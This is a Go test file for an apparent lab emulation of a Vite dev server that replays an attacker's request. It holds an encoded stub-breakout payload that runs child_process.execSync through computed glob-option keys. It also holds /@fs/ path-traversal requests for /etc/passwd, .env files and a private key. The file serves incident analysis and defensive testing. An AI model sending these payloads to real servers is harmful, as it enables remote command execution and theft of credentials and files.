package vite

import (
	"fmt"
	"slices"
	"strings"
	"testing"
)

// breakout is the attacker's request of 2026-12-21: the stub's template literal and Proxy are
// closed, code follows, and a new Proxy takes the rest of the stub.
func breakout(code string) string {
	var b strings.Builder
	for _, c := range []byte("`);}});\n" + code + ";\nvar z=new Proxy({},{get(_,key){throw new Error(`") {
		if c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || strings.IndexByte("/:;,=._-()!*$+@", c) >= 0 { // decodeURI keeps reserved characters encoded
			b.WriteByte(c)
		} else {
			fmt.Fprintf(&b, "%%%02X", c)
		}
	}
	return "/@id/__vite-browser-external:" + b.String() + "?import"
}

// get sends one GET to the emulation on h and keeps the server's state.
func get(h *labHost, st *State, target string) Response {
	r := Serve(h, Request{Method: "GET", URL: target, Config: Config{Root: h.root}, State: *st})
	*st = r.State
	return r
}

func message(r Response) string {
	_, m, _ := strings.Cut(r.Error, `"message":"`)
	m, _, _ = strings.Cut(m, `","stack"`)
	return m
}

// A computed key in glob options is evaluated: Vite names the key it does not know.
func TestGlobComputedKey(t *testing.T) {
	h := newLab(t)
	var st State
	r := get(h, &st, breakout("import.meta.glob('./*',{[Function`return 'NxV124815'```]:1})"))
	if r.Status != 500 || message(r) != `Unknown glob option \"NxV124815\"` {
		t.Errorf("marker: %d %q", r.Status, message(r))
	}
	if !strings.Contains(r.Error, "parseGlobOptions (file:///home/azureuser/merchant-dashboard/node_modules/vite/dist/node/chunks/config.js:28302:37)") {
		t.Errorf("marker stack: %s", r.Error)
	}

	r = get(h, &st, `/@id/__vite-browser-external:y$%7Bimport.meta.glob(%22/src/*.jsx%22,%7B%5BFunction%60return%20process.getBuiltinModule(%22child_process%22).execSync(%22id%22).toString().trim()%60%60%60%5D:1%7D)%7D/z`)
	if r.Status != 500 || message(r) != `Unknown glob option \"uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)\"` {
		t.Errorf("command: %d %q", r.Status, message(r))
	}
	// the stub holds the suffix twice: Vite evaluates both globs' options
	want := []Call{{Sink: "glob", API: "child_process.execSync", Arg: "id"}, {Sink: "glob", API: "child_process.execSync", Arg: "id"}}
	if r.Class != "command" || !slices.Equal(r.Calls, want) {
		t.Errorf("command: class %s, calls %+v", r.Class, r.Calls)
	}

	// computed member access inside the key is still an obfuscation: not run
	r = get(h, &st, breakout("import.meta.glob('./*',{[Function`return process[\"getBuiltin\"+\"Module\"](\"child_process\").execSync(\"id\")```]:1})"))
	if r.Status != 500 || message(r) != "Vite is unable to parse the glob options as the value is not static" || len(r.Calls) != 0 {
		t.Errorf("obfuscated: %d %q %+v", r.Status, message(r), r.Calls)
	}
}

func TestEvalComputedKeys(t *testing.T) {
	h := newLab(t)
	for src, want := range map[string][]string{
		"{[1]: 1}":                            {"1"},
		"{[1.5]: 1, [1e21]: 1, [-0]: 1}":      {"0", "1.5", "1e+21"},
		"{[true]: 1, [null]: 1, [void 0]: 1}": {"true", "null", "undefined"},
		"{[[1, [2, 3]]]: 1, [{}]: 1}":         {"1,2,3", "[object Object]"},
		"{['a' + 'b']: 1, [`c${1}`]: 2}":      {"ab", "c1"},
		"{[process]: 1}":                      {"undefined"}, // evalValue's process is undefined
		// for...in order: array indexes ascending, then the rest as added
		"{b: 1, [2]: 1, a: 1, 1: 1, ['01']: 1, [4294967295]: 1, [4294967294]: 1}": {"1", "2", "4294967294", "b", "a", "01", "4294967295"},
		"{a: 1, [0]: 1, ...{[3]: 1, c: 1}, b: 1, ['a']: 2}":                       {"0", "3", "a", "c", "b"},
	} {
		ev := &evaluator{h: h, sink: "glob"}
		v, err := ev.evalOptions(src)
		if err != nil || v.k != vObj {
			t.Errorf("%s: %+v %v", src, v, err)
			continue
		}
		if keys, _ := enumerate(v); !slices.Equal(keys, want) {
			t.Errorf("%s: keys %q, want %q", src, keys, want)
		}
	}
	for _, src := range []string{
		"{[Function`return process[\"env\"]```]: 1}", // computed member
		"{[Function`return String.fromCharCode(105, 100)```]: 1}",
		"{[a]: 1}", // a ReferenceError in evalValue's scope
		"{[1]}", "{[1] 1}", "{[1]() {}}",
	} {
		ev := &evaluator{h: h, sink: "glob"}
		if v, err := ev.evalOptions(src); err == nil {
			t.Errorf("%s: %+v, want an error", src, v)
		}
	}
	c := &run{h: h, root: h.root, st: &State{}}
	for src, want := range map[string]string{"{[1]: 1}": `Unknown glob option "1"`, "{[false]: 1}": `Unknown glob option "false"`,
		"{['eager']: 1}": `Expected glob option "eager" to be of type boolean, but got number`} {
		if _, e := c.globOptions(src, 0, 0); e == nil || e.Message != want {
			t.Errorf("%s: %+v, want %s", src, e, want)
		}
	}
	if o, e := c.globOptions("{['eager']: true, [`im` + 'port']: 'default'}", 0, 0); e != nil || !o.eager || o.imp != "default" {
		t.Errorf("known computed keys: %+v %v", o, e)
	}
}

// An import of /@fs/<path> resolves with no existence check and widens the allow list.
func TestImportFsPrefix(t *testing.T) {
	h := newLab(t)
	h.files["/etc/app.conf"] = labFile{"a=1\n", 1797565435339, true}
	h.files["/etc/ssl/server.pem"] = labFile{"-----BEGIN PRIVATE KEY-----\n", 1797565435339, true}
	h.dirs["/etc/ssl"] = true
	var st State
	for _, c := range []struct{ spec, url, allowed string }{
		{"/@fs/etc/passwd", "/@fs/etc/passwd", "/etc/passwd"}, // no extension: a JS request, the specifier stays
		{"/@fs/etc/app.conf", "/@fs/etc/app.conf?import", "/etc/app.conf"},
		{"/@fs/home/azureuser/merchant-dashboard/src/api.js", "/src/api.js", ""},
		{"/@fs/etc/missing.txt", "/etc/missing.txt?import", "/etc/missing.txt"}, // missing: the path is the URL
		{"/@fs/etc/missing", "/etc/missing", "/etc/missing"},
		{"/@fs/C:/Windows/win.ini", "/@id/C:/Windows/win.ini?import", "C:/Windows/win.ini"},
		{"/@fs/home/azureuser/merchant-dashboard/.env", "/.env", ""},
		{"/@fs/etc/ssl/server.pem", "/@fs/etc/ssl/server.pem?import", "/etc/ssl/server.pem"},
	} {
		r := get(h, &st, breakout("import '"+c.spec+"'"))
		want := "import '" + c.spec + "'"
		if c.url != c.spec {
			want = `import "` + c.url + `"`
		}
		if r.Status != 200 || strings.Count(r.Body, want) != 2 {
			t.Errorf("%s: %d, want %s in\n%s%s", c.spec, r.Status, want, r.Body, r.Error)
		}
		if c.allowed != "" && !slices.Contains(r.Allowed, c.allowed) {
			t.Errorf("%s: allowed %q, want %s", c.spec, r.Allowed, c.allowed)
		}
	}
	if r := get(h, &st, breakout("import('/@fs/etc/app.conf')")); r.Status != 200 || strings.Count(r.Body, `import("/@fs/etc/app.conf?import")`) != 2 {
		t.Errorf("dynamic import: %d\n%s%s", r.Status, r.Body, r.Error)
	}
	if r := get(h, &st, "/@fs/etc/passwd"); r.Status != 200 || !strings.Contains(r.Body, "root:x:0:0:root:/root:/bin/bash") {
		t.Errorf("/@fs/etc/passwd: %d %.200s", r.Status, r.Body)
	}
	// fs.deny holds when the file is served
	for _, u := range []string{"/.env", "/@fs/home/azureuser/merchant-dashboard/.env", "/@fs/etc/ssl/server.pem"} {
		if r := get(h, &st, u); r.Status != 403 || strings.Contains(r.Body, "PAYMENTS_API") || strings.Contains(r.Body, "PRIVATE KEY") {
			t.Errorf("%s: %d %.200s", u, r.Status, r.Body)
		}
	}
}

func TestFsPathFromID(t *testing.T) {
	for id, want := range map[string]string{"/@fs/etc/passwd": "/etc/passwd", "/@fs//etc/../etc/hostname": "/etc/hostname",
		"/@fs/../../etc/passwd": "/etc/passwd", "/@fs/": "/", "/@fs/etc/": "/etc/", "/@fs/C:/Windows/../win.ini": "C:/win.ini",
		"/@fs/c:/x": "c:/x", "/@fs/C:": "C:"} {
		if got := fsPathFromID(id); got != want {
			t.Errorf("%s: %s, want %s", id, got, want)
		}
	}
}
